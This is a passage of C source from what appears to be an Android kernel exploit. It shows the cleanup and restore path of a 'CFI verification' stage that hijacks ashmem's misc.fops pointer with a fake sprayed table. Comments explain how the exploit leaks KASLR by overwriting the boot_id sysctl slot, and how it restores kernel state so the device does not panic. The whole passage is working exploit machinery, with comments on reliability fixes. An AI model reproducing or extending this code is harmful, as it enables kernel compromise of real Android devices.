  ssize_t ra = configfs_read_once(fd, misc_fops, &after, sizeof(after));
  fops_after = after;
  // AUDIT R42 (C1): 恢复真表比较同样掩颜色位并兼容 p0/canonical 别名。
  if (ra != (ssize_t)sizeof(after) || !fops_is_real_table(after)) {
    cfi_last_step = 6;
    cfi_last_errno = errno;
    goto fail;
  }
  /* AUDIT R42 (C2): misc.fops 已验证恢复为真表——此后即便 owner 清零失败
   * 返回 0，也非 dirty 返回，不得再让主线程重复走 dirty 恢复。 */
  misc_fops_maybe_fake = 0;
  dirty = 0;

  uint64_t null_owner = 0;
  ssize_t owner =
    configfs_write_once(fd, fake_fops, &null_owner, sizeof(null_owner));
  /* AUDIT R42 (B): fd 归 g_fake_fops_fd 持有则保持打开，供后续恢复屏障使用。 */
  if (fd != g_fake_fops_fd) {
    if (close(fd) != 0) {
      pr_info("try_cfi close errno=%d (non-fatal)\n", errno);
    }
  }
  if (owner == (ssize_t)sizeof(null_owner) &&
      restore == (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 0;
    cfi_last_errno = 0;
    pr_success("【4/7 CFI验证】成功\n");
    atomic_store(&cfi_stage_done, 1);
    misc_fops_maybe_fake = 0; /* verified + restored */
    return 1;
  }
  cfi_last_step = 7;
  cfi_last_errno = errno;
  return 0;

fail: ; /* C 语法兼容：标签后先接空语句再声明变量 */
  /* AUDIT R42 (B): fail 恢复优先使用已验证的 g_fake_fops_fd；若当前 fd 即该
   * 假 fd 则继续使用，绝不关闭仍由 g_fake_fops_fd 引用的描述符。 */
  int wfd = g_fake_fops_fd >= 0 ? g_fake_fops_fd : fd;
  /*
   * AUDIT A-4 (round 21, 2026-12-12): the slide stage overwrites the boot_id
   * sysctl render slot during pselect — that is how the KASLR leak works — so
   * /proc/sys/kernel/random/boot_id is already polluted the moment the hijack
   * lands. The repair used to live ONLY on the success path (the
   * restore_slide_boot_id() call above, just before leak_kernel_base()), so
   * EVERY `goto fail` skipped it. That is the 2026-12-12 on-device incident:
   * the slide route never reached the success path, the repair never ran, and
   * boot_id stayed full of kernel-pointer bytes
   * (00000000-0000-0000-e894-222a80ffffff) — every newly forked process
   * crashes until the device is rebooted.
   *
   * Repair it HERE too, and specifically BEFORE any park_forever() below, so
   * that even the "both fops encodings failed, the kernel is still pointing at
   * our page" branch leaves a clean boot_id behind. A reboot would also fix
   * boot_id, but we must not depend on the operator actually rebooting.
   *
   * Deliberately NON-FATAL: a failed repair must not change the control flow.
   * A polluted boot_id is bad, a half-restored fops table is fatal, so the
   * fops restore below always runs and owns the restore/park decision (no
   * goto here on purpose). Placing the call first is safe for the write
   * primitive: configfs_write_once() operates through THIS already-open fd
   * (f_op was captured at open time), it does not depend on
   * *ashmem_misc.fops still being hijacked, and both writes (loggers[1] and
   * the render slot) are plain 8-byte stores. If the repair cannot confirm,
   * restore_slide_boot_id() simply returns 0 — it never exits, and it re-reads
   * /proc first, so repeat calls (e.g. after the success-path call above)
   * are idempotent no-ops.
   *
   * fd is guaranteed valid here: every `goto fail` sits after the `fd < 0`
   * park at the top of this function.
   */
  if (!restore_slide_boot_id(wfd)) {
    pr_warning("cfi fail: boot_id repair did not confirm (non-fatal); "
               "device may need a reboot for apps to launch cleanly\n");
    fsync(STDERR_FILENO);
  }

  if (dirty) {
    /* AUDIT R42 (C3): 删除 !kaslr_done 时用未加 slide 的 canon_addr 备用恢复，
     * 统一只用 KASLR 无关的 p0_data_alias(ASHMEM_FOPS) 有限重试 3 次。 */
    uint64_t original_fops_fail = p0_data_alias(ASHMEM_FOPS);
    int restored_ok = 0;
    ssize_t rw = -1, rr = -1;
    uint64_t after_fail = 0;
    for (int rtry = 0; rtry < 3; rtry++) {
      rw = configfs_write_once(wfd, misc_fops, &original_fops_fail,
                               sizeof(original_fops_fail));
      after_fail = 0;
      rr = configfs_read_once(wfd, misc_fops, &after_fail, sizeof(after_fail));
      if (rr == (ssize_t)sizeof(after_fail)) {
        fops_after = after_fail;
      }
      if (rr == (ssize_t)sizeof(after_fail) &&
          (after_fail & FOPS_PTR_MASK) ==
              (original_fops_fail & FOPS_PTR_MASK)) {
        restored_ok = 1;
        break;
      }
      usleep(10000);
    }
    /*
     * AUDIT C-4/C-5 (2026-12-05): verify the restore actually landed. A
     * silently failed restore leaves the kernel pointing *misc.fops at our
     * page; once the process exits that page is recycled and every later
     * open("/dev/ashmem") walks a dangling table → PANIC_ON_OOPS.
     */
    if (restored_ok) {
      /* AUDIT R42 (C2): fail 主恢复已验证成功，清 dirty / maybe_fake。 */
      misc_fops_maybe_fake = 0;
      dirty = 0;
      pr_success("cfi fail: restored misc.fops via p0 alias %016llx\n",
                 (unsigned long long)original_fops_fail);
      fsync(STDERR_FILENO);
    } else {
      cfi_dirty_seen = 1;
      fops_after = after_fail;
      pr_warning("cfi fail: MISC.FOPS RESTORE FAILED after 3 tries "
                 "(w=%zd r=%zd want=%016llx got=%016llx)\n",
                 rw, rr, (unsigned long long)original_fops_fail,
                 (unsigned long long)after_fail);
      fsync(STDERR_FILENO);
      arm_kernel_dirty_guard();
      park_forever("*ashmem_misc.fops could not be restored to p0 real fops "
                   "after 3 retries; the kernel still points at the sprayed "
                   "page.");
    }
    uint64_t null_owner_fail = 0;
    if (!dirty) {
      configfs_write_once(
          wfd, fake_fops, &null_owner_fail, sizeof(null_owner_fail));
    }
  }
  /* AUDIT R42 (B): 不关闭仍由 g_fake_fops_fd 引用的 fd。 */
  if (fd != g_fake_fops_fd) {
    if (close(fd) != 0) {
      pr_info("try_cfi fail close errno=%d (non-fatal)\n", errno);
    }
  }
  return 0;
}
